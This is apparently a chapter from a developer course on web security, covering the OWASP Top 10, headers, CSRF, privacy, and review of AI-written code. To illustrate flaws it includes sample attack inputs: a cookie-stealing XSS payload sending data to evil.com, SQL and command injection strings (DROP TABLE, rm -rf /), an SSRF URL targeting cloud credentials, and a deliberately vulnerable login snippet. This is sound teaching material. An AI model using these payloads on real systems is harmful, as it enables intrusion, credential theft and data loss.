# 11 — Security (Non-Negotiable)

> **Prerequisite:** Chapters 06, 08 (Authentication, Backend Architecture)
> **What you'll learn:** The OWASP Top 10, practical security for every layer of your application, data privacy requirements, and how to build security into your development workflow.

---

## 1 — Concept Explanation

Security is not a feature you add later. It's a **property of every design decision you make**. In 2026, AI writes code fast — but it doesn't automatically write *secure* code. You are the security reviewer.

### 1.1 The OWASP Top 10 — Know Every One

The OWASP (Open Web Application Security Project) Top 10 is the industry-standard list of the most critical web application security risks.

**#1 — Broken Access Control**

The most dangerous and most common vulnerability. Users accessing resources they shouldn't.

```
The bug:
  GET /api/users/456/billing    ← User 123 accesses User 456's billing data
  
  The server checks: "Is this request authenticated?" → Yes (valid JWT)
  The server does NOT check: "Is user 123 allowed to see user 456's data?" → Bug!

The fix:
  Every endpoint must verify:
  1. Is the user authenticated? (token valid?)
  2. Is the user authorized for THIS specific resource? (user_id matches, or user has admin role)
```

**Real-world examples:**
- **IDOR (Insecure Direct Object Reference):** Change `order_id=123` to `order_id=456` in the URL and see someone else's order. Fix: Always verify the resource belongs to the authenticated user.
- **Privilege escalation:** Regular user sends request to admin endpoint (e.g., `POST /api/admin/delete-user`). Fix: Role-based middleware on every admin route.
- **Missing function-level access control:** Frontend hides the "delete" button for non-admins, but the API doesn't check. Fix: Authorization is always enforced server-side.

**#2 — Cryptographic Failures**

Sensitive data not properly protected.

```
Failures:
- Passwords stored in plain text or with MD5/SHA-256 (crackable)
- Data transmitted over HTTP (not HTTPS)
- API keys hardcoded in source code
- Sensitive data in logs ("User 123 password reset with token: abc123")
- Weak encryption algorithms

Fixes:
- Password hashing: bcrypt (cost factor 12+), argon2, or scrypt
- HTTPS everywhere, HSTS header enforced
- Secrets in environment variables or secrets manager
- Structured logging with PII scrubbing
- TLS 1.3, AES-256 for encryption at rest
```

**#3 — Injection**

Attacker injects malicious code into your application's data inputs.

**SQL Injection:**
```
Vulnerable:
  query = "SELECT * FROM users WHERE email = '" + userInput + "'"
  
  If userInput = "'; DROP TABLE users; --"
  Query becomes: SELECT * FROM users WHERE email = ''; DROP TABLE users; --'
  → Database is gone.

Safe (parameterized query):
  query = "SELECT * FROM users WHERE email = $1"
  params = [userInput]
  → User input is treated as DATA, never as SQL code.
```

ORMs (Prisma, Drizzle) automatically use parameterized queries. But raw SQL queries in your code must use parameters.

**XSS (Cross-Site Scripting):**
```
Vulnerable:
  <div>{userInput}</div>
  
  If userInput = "<script>fetch('https://evil.com/steal?cookie='+document.cookie)</script>"
  → Attacker steals every visitor's cookies.

Safe:
  React automatically escapes output by default.
  But: dangerouslySetInnerHTML bypasses this → never use with user data.
  Use DOMPurify if you must render HTML from users.
```

**Command Injection:**
```
Vulnerable:
  exec("convert " + userFilename + " output.png")
  
  If userFilename = "; rm -rf / ;"
  → Server is wiped.

Safe:
  Use parameterized command execution.
  Validate filenames against an allowlist pattern.
  Run in sandboxed containers.
```

**#4 — Insecure Design**

Security flaws in the architecture itself, not just the implementation.

```
Examples:
- Password reset that reveals whether an email is registered
  → Allows attackers to enumerate users
  → Fix: Always say "If this email exists, we sent a reset link"

- No rate limit on "verify code" endpoint
  → Attacker brute-forces 6-digit verification codes (1M possibilities in minutes)
  → Fix: Rate limit + exponential lockout + longer codes

- Business logic bypass: Apply coupon code multiple times
  → Fix: Track coupon usage in database with unique constraint on (user_id, coupon_id)
```

**#5 — Security Misconfiguration**

Default or incorrect settings that create vulnerabilities.

```
Common misconfigurations:
- Default admin credentials left in place
- Debug mode enabled in production (exposes stack traces, environment variables)
- Overly permissive CORS (Access-Control-Allow-Origin: *)
- Directory listing enabled (exposes file structure)
- Unnecessary HTTP methods enabled (TRACE, OPTIONS)
- Cloud storage buckets publicly accessible (S3 bucket misconfigurations)
- Database exposed to the internet (should be internal network only)

Fix:
- Security checklists before every production deployment
- Infrastructure as Code (ensures consistent, audited configuration)
- Principle of least privilege for all services
```

**#6 — Vulnerable and Outdated Components**

Using packages with known security vulnerabilities.

```
Check:
  npm audit                          → Shows known vulnerabilities
  npx npm-check-updates              → Shows outdated packages
  GitHub Dependabot                   → Auto-creates PRs for updates
  Snyk                               → Deep vulnerability scanning

Critical rule:
- Run `npm audit` in CI/CD → fail the pipeline on high/critical vulns
- Update dependencies regularly (monthly at minimum)
- Pin dependency versions (use package-lock.json)
```

**#7 — Identification and Authentication Failures**

Weak authentication mechanisms.

```
Failures:
- No rate limiting on login (brute-force attacks)
- Weak password requirements (no minimum length/complexity)
- Sessions that never expire
- Password reset tokens that don't expire
- No MFA option for sensitive accounts

Fixes:
- Rate limit login: 5 attempts per minute per IP + account lockout
- Password requirements: 12+ characters, check against breached passwords (HaveIBeenPwned API)
- Session timeout: 30 min inactive, 24 hour absolute
- Reset tokens: 15 minute expiry, single use
- MFA: Offer TOTP (authenticator app), require for admin accounts
```

**#8 — Software and Data Integrity Failures**

Attacks on the software supply chain and update mechanisms.

```
Risks:
- Malicious npm packages that steal credentials
- Compromised CI/CD pipeline injects malicious code
- Unsigned auto-updates could be tampered with

Fixes:
- Use lock files (package-lock.json) — pins exact versions
- Audit new dependencies before adding
- Verify CI/CD pipeline integrity (signed commits, protected branches)
- Sub-resource integrity (SRI) for CDN-hosted scripts
- npm install --ignore-scripts for initial install (review scripts manually)
```

**#9 — Security Logging and Monitoring Failures**

Not detecting attacks because you're not watching.

```
What to log:
- All authentication events (login success, failure, logout)
- Authorization failures (user tried to access forbidden resource)
- Input validation failures (possible injection attempts)
- API rate limit triggers
- Admin actions (user deletion, role changes)
- Webhook signature verification failures

What NOT to log:
- Passwords (even hashed ones)
- Full credit card numbers
- Session tokens / JWTs
- PII beyond what's needed for investigation

Alert on:
- Spike in 401/403 errors (possible attack)
- Login failures exceeding threshold (brute force)
- Requests from known malicious IPs
- SQL error patterns in logs (possible injection attempts)
```

**#10 — Server-Side Request Forgery (SSRF)**

Attacker tricks your server into making requests to internal services.

```
Vulnerable:
  User provides URL: "https://example.com/image.png"
  Server fetches it: fetch(userProvidedUrl)  → renders image
  
  Attack: User provides: "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
  → Server fetches AWS metadata → Attacker gets IAM credentials
  → Attacker now has access to your AWS account

Fix:
- Validate URLs against an allowlist of domains
- Block requests to private IP ranges (10.x.x.x, 172.16.x.x, 169.254.x.x)
- Use a URL validation library
- Run URL-fetching code in an isolated network without access to internal services
```

### 1.2 Practical Security Measures

**Content Security Policy (CSP):**

A HTTP header that tells the browser what content sources are allowed:
```
Content-Security-Policy:
  default-src 'self';                    → Only load resources from own domain
  script-src 'self' 'nonce-abc123';      → Only run scripts from self or with matching nonce
  style-src 'self' 'unsafe-inline';      → Allow inline styles (Tailwind needs this)
  img-src 'self' cdn.example.com;        → Images from self or CDN
  connect-src 'self' api.example.com;    → API calls to self or API domain
```
CSP prevents XSS by blocking execution of injected scripts.

**CSRF (Cross-Site Request Forgery) Protection:**

```
The attack:
  1. User is logged into bank.com (session cookie)
  2. User visits evil.com
  3. Evil.com has: <form action="https://bank.com/transfer" method="POST">
     <input type="hidden" name="to" value="attacker" />
     <input type="hidden" name="amount" value="10000" />
  4. Form auto-submits → browser sends bank cookie → transfer executes

Prevention:
  - CSRF tokens: Server generates unique token per session, embedded in forms.
    Server rejects requests without valid token.
  - SameSite cookie attribute: SameSite=Lax prevents cookies from being sent
    on cross-site POST requests.
  - API routes: Use Authorization header (not cookies) → immune to CSRF.
```

**Security Headers Checklist:**
```
Strict-Transport-Security: max-age=31536000; includeSubDomains
  → Forces HTTPS for 1 year

X-Content-Type-Options: nosniff
  → Prevents MIME type sniffing

X-Frame-Options: DENY
  → Prevents your site from being embedded in iframes (clickjacking)

Referrer-Policy: strict-origin-when-cross-origin
  → Controls what referrer information is shared

Permissions-Policy: camera=(), microphone=(), geolocation=()
  → Disables browser features you don't use
```

### 1.3 Data Privacy

**GDPR (EU) and CCPA (California):**

As a developer, you must implement:
- **Right to access:** User can request all data you have about them (data export)
- **Right to deletion:** User can request you delete all their data
- **Consent management:** Users must opt-in to data collection (not opt-out)
- **Data minimization:** Only collect data you actually need
- **Breach notification:** Notify users within 72 hours of a data breach

**Implementation requirements:**
```
1. Data export endpoint: GET /api/me/data-export → Returns all user data as JSON/ZIP
2. Account deletion endpoint: DELETE /api/me → Schedules full data deletion
3. Deletion cascade: User data, orders, comments, uploads — all must be deleted or anonymized
4. Audit trail: Log who deleted what and when
5. Data retention policy: Automatically delete data older than retention period
```

**PII (Personally Identifiable Information) Protection:**
- Encrypt PII at rest (database-level encryption or field-level encryption)
- Encrypt in transit (HTTPS, TLS)
- Mask PII in logs (`user@example.com` → `u***@example.com`)
- Limit access to PII (need-to-know basis)
- Separate PII storage from general data when possible

---

## 2 — Why This Matters in Real Companies

### The Cost of Security Failures

| Breach | Year | Impact |
|--------|------|--------|
| Equifax | 2017 | 147M records exposed. $575M settlement. Apache Struts vulnerability left unpatched. |
| Capital One | 2019 | 100M records. SSRF vulnerability in AWS WAF configuration. |
| SolarWinds | 2020 | Nation-state supply chain attack. Malicious code in a software update. |
| Log4Shell | 2021 | Critical vulnerability in Log4j (Java logging library). Affected millions of applications worldwide. |
| MOVEit | 2023 | SQL injection in file transfer software. 2000+ organizations compromised. |

**Common thread:** Most breaches exploit well-known vulnerability categories (OWASP Top 10). They're prevented by basic security practices.

### Security at Different Company Stages

**Startup:** HTTPS everywhere, parameterized queries, auth via a provider (Clerk/Auth0), `npm audit` in CI, basic rate limiting. This covers 80% of risks.

**Growth:** Security headers, CSP, dependency scanning (Snyk), penetration testing, SOC 2 preparation, incident response plan.

**Enterprise:** Bug bounty program, WAF (Web Application Firewall), DDoS mitigation, advanced threat monitoring, compliance certifications (SOC 2, ISO 27001, HIPAA).

---

## 3 — Architecture Mental Model

### Defense in Depth

Security is layers. If one layer fails, the next catches the attack.

```
Layer 1: Network
  ├── CDN/WAF (Cloudflare) — block malicious traffic, DDoS protection
  ├── Firewall rules — only allow necessary ports/IPs
  └── VPC — database and internal services not internet-accessible

Layer 2: Transport
  ├── HTTPS/TLS everywhere
  ├── HSTS header — force HTTPS
  └── Certificate pinning (mobile apps)

Layer 3: Application
  ├── Input validation (Zod/Joi) on every request
  ├── Output encoding (prevent XSS)
  ├── CSRF protection
  ├── Rate limiting
  └── Security headers (CSP, X-Frame-Options, etc.)

Layer 4: Authentication & Authorization
  ├── Strong password hashing (argon2/bcrypt)
  ├── JWT with short expiry
  ├── Server-side authorization checks on every request
  ├── Principle of least privilege
  └── MFA for sensitive operations

Layer 5: Data
  ├── Encryption at rest (database, file storage)
  ├── Encryption in transit (TLS)
  ├── PII masking in logs
  ├── Backup encryption
  └── Data retention and deletion policies

Layer 6: Monitoring
  ├── Security event logging
  ├── Anomaly detection
  ├── Alert on suspicious patterns
  └── Incident response plan
```

---

## 4 — How AI Will Be Used Here

### Security Tasks AI Can Help With

**Security review:**
"Review this Express middleware for security vulnerabilities. Check for injection, broken access control, and missing validation."

**CSP generation:**
"Generate a Content Security Policy header for my Next.js app that uses Tailwind CSS, Google Fonts, Stripe.js, and connects to api.myapp.com."

**Security header configuration:**
"Generate security headers middleware for my Fastify API. Include HSTS, CSP, X-Content-Type-Options, X-Frame-Options, and Referrer-Policy."

**Vulnerability analysis:**
"I'm using these npm packages (list). Check for known CVEs and suggest alternatives for vulnerable packages."

### What You MUST Verify (AI Gets Security Wrong)

1. **AI generates code with SQL injection:** If AI writes raw SQL string concatenation, fix it immediately.
2. **AI skips authorization checks:** AI often generates endpoints that check authentication but not authorization.
3. **AI uses weak crypto:** AI might use Math.random() for tokens instead of crypto.randomBytes().
4. **AI exposes sensitive data:** AI might log or return full error stacks, environment variables, or internal system details.
5. **AI suggests permissive CORS:** `Access-Control-Allow-Origin: *` is a red flag for authenticated APIs.
6. **AI hardcodes secrets:** AI might put API keys directly in code instead of environment variables.

**Rule: Every AI-generated endpoint needs a security review. This is your non-delegable responsibility.**

---

## 5 — Common Engineering Mistakes

### Mistake 1: Security as an Afterthought
**What happens:** Team builds the entire app, then "adds security" before launch.
**Result:** Fundamental architecture doesn't support security. Retrofitting is expensive and incomplete.
**Fix:** Security is designed in from day one. Auth, validation, and access control in the first sprint.

### Mistake 2: Trusting the Frontend
**What happens:** Price is validated on the frontend: "if price < 0, show error." But the API doesn't validate.
**Result:** Attacker sends: `POST /api/orders { price: -100 }` → gets paid $100 instead of paying.
**Fix:** Server-side validation on every input. Frontend validation is for UX, not security.

### Mistake 3: Overly Permissive CORS
**What happens:** `Access-Control-Allow-Origin: *` on an authenticated API.
**Result:** Any website can make authenticated requests to your API using the user's credentials.
**Fix:** Allowlist specific origins. Only your frontend domain(s) should be allowed.

### Mistake 4: Logging Sensitive Data
**What happens:** `console.log("User login:", { email, password, token })` in production.
**Result:** Passwords and tokens in log files accessible to anyone with log access.
**Fix:** Structured logging with explicit field selection. Never log passwords, tokens, or unmasked PII.

### Mistake 5: Not Rotating Secrets
**What happens:** Same API key used for 3 years. Same database password since launch.
**Result:** If any developer who ever had access goes rogue, or a laptop is stolen, credentials are compromised.
**Fix:** Secrets rotation schedule. Use secrets management (AWS Secrets Manager, Doppler). API keys should be rotatable without downtime.

---

## 6 — Practical Exercises

### Exercise 1: Security Audit
Audit this API code for security vulnerabilities:

```javascript
app.post('/api/login', async (req, res) => {
  const { email, password } = req.body;
  const user = await db.query(`SELECT * FROM users WHERE email = '${email}'`);
  if (user && user.password === password) {
    const token = jwt.sign({ userId: user.id, role: user.role }, 'secret123', { expiresIn: '30d' });
    res.json({ token, user });
  } else {
    res.status(401).json({ error: `Invalid credentials for ${email}` });
  }
});
```

How many vulnerabilities can you find? (There are at least 8.)

### Exercise 2: Design Secure File Upload
Design a secure file upload system. Consider:
- What file types are allowed? How do you validate? (Don't trust the extension)
- What's the maximum file size? How do you enforce it?
- Where are files stored? Who can access them?
- How do you prevent path traversal attacks?
- How do you scan for malware?
- How do you generate safe download URLs?

### Exercise 3: GDPR Implementation Plan
You've built a SaaS app with users, projects, comments, and file uploads. A user requests data deletion. Design:
- What data must be deleted?
- What data must be anonymized (kept for business records but de-identified)?
- What's the cascading deletion order?
- How do you handle data in backups?
- What's the timeline (GDPR requires deletion within 30 days)?

### Exercise 4: Threat Model
For a B2B SaaS application with multi-tenant data, perform a basic threat model:
- What are the most valuable assets?
- Who are the potential attackers?
- What are the attack vectors?
- What controls should be in place?
- What's the blast radius if each control fails?

---

## 7 — Real Production Examples

### Stripe: Security as a Core Product
- **PCI DSS Level 1** compliance — the highest level of payment security certification
- **Stripe.js** keeps card numbers off your server entirely (tokenization)
- **Radar** — ML-based fraud detection analyzing billions of data points
- **Restricted API keys** — scoped permissions per key, not one master key
- **Lesson:** For Stripe, security IS the product. Customers trust Stripe because of their security posture.

### Cloudflare: Defending the Internet
- **WAF (Web Application Firewall)** blocks the OWASP Top 10 automatically
- **DDoS mitigation** handling attacks of 71 million requests/second
- **Zero Trust architecture** — even internal services require authentication
- **SSL/TLS for free** — made HTTPS the default for the internet
- **Lesson:** Security at the edge (before traffic reaches your server) prevents the majority of attacks.

### Google: Project Zero
- **Dedicated team** that finds zero-day vulnerabilities in all software (not just Google's)
- **90-day disclosure policy** — publicly discloses vulnerabilities after giving vendors 90 days to patch
- **BeyondCorp** — Google's zero-trust security model (no VPN needed, every access authenticated)
- **Lesson:** Security is an industry-wide responsibility. Contributing to security for everyone benefits everyone.

### Log4Shell: A Supply Chain Wake-Up Call
- **December 2021:** Critical vulnerability discovered in Log4j, a Java logging library used by millions of applications
- **Impact:** Remote code execution — attacker could take full control of any affected server
- **Root cause:** A feature allowing JNDI lookups in log messages → user input in log patterns → arbitrary code execution
- **Response:** Massive industry-wide patching effort over Christmas 2021
- **Lesson:** Your security is only as strong as your dependencies. Monitor and update aggressively.

---

## 8 — Resources

### Books
| Title | Author | Type | Why Read It |
|-------|--------|------|-------------|
| *Web Application Security* | Andrew Hoffman | Book | Practical web security from offensive and defensive perspectives |
| *API Security in Action* | Neil Madden | Book | Securing APIs — directly relevant to what you're building |
| *The Web Application Hacker's Handbook* | Stuttard & Pinto | Book | Understanding attacks to build better defenses |
| *Threat Modeling* | Adam Shostack | Book | Systematic approach to identifying security risks |

### Online Resources
| Title | Type | Link |
|-------|------|------|
| OWASP Top 10 | Reference | https://owasp.org/www-project-top-ten |
| OWASP Cheat Sheet Series | Reference | https://cheatsheetseries.owasp.org |
| PortSwigger Web Security Academy | Free Course | https://portswigger.net/web-security |
| Mozilla Web Security Guidelines | Reference | https://infosec.mozilla.org/guidelines/web_security |
| Have I Been Pwned | Tool | https://haveibeenpwned.com |
| Snyk Vulnerability Database | Tool | https://snyk.io/vuln |

### Engineering Blogs
| Title | Company | Type | Link |
|-------|---------|------|------|
| Cloudflare Security Blog | Cloudflare | Blog | https://blog.cloudflare.com/tag/security |
| Google Project Zero | Google | Blog | https://googleprojectzero.blogspot.com |
| GitHub Security Blog | GitHub | Blog | https://github.blog/security |
| Stripe Security Documentation | Stripe | Documentation | https://stripe.com/docs/security |

### YouTube
| Title | Creator | Type | Link |
|-------|---------|------|------|
| OWASP Top 10 Explained | The Cyber Mentor | Video | https://www.youtube.com/@TCMSecurityAcademy |
| Web Security Fundamentals | LiveOverflow | Video | https://www.youtube.com/@LiveOverflow |
| API Security Best Practices | ByteByteGo | Video | https://www.youtube.com/@ByteByteGo |

---

## Summary

Security is non-negotiable. Key principles:

1. **Know the OWASP Top 10** — These cover 90% of web security risks
2. **Validate all input server-side** — Never trust the client. Use Zod/Joi/Pydantic.
3. **Authorization on every endpoint** — Not just authentication. Check permissions server-side.
4. **Defense in depth** — Multiple security layers. If one fails, others catch the attack.
5. **Monitor and log security events** — You can't defend against what you can't see.
6. **Review AI-generated code for security** — AI doesn't automatically write secure code. This is YOUR job.
7. **Update dependencies** — Most breaches exploit known vulnerabilities in outdated software.

> **Next:** [12 — Observability](12-observability.md) — Logs, metrics, traces, and knowing what's happening in production.
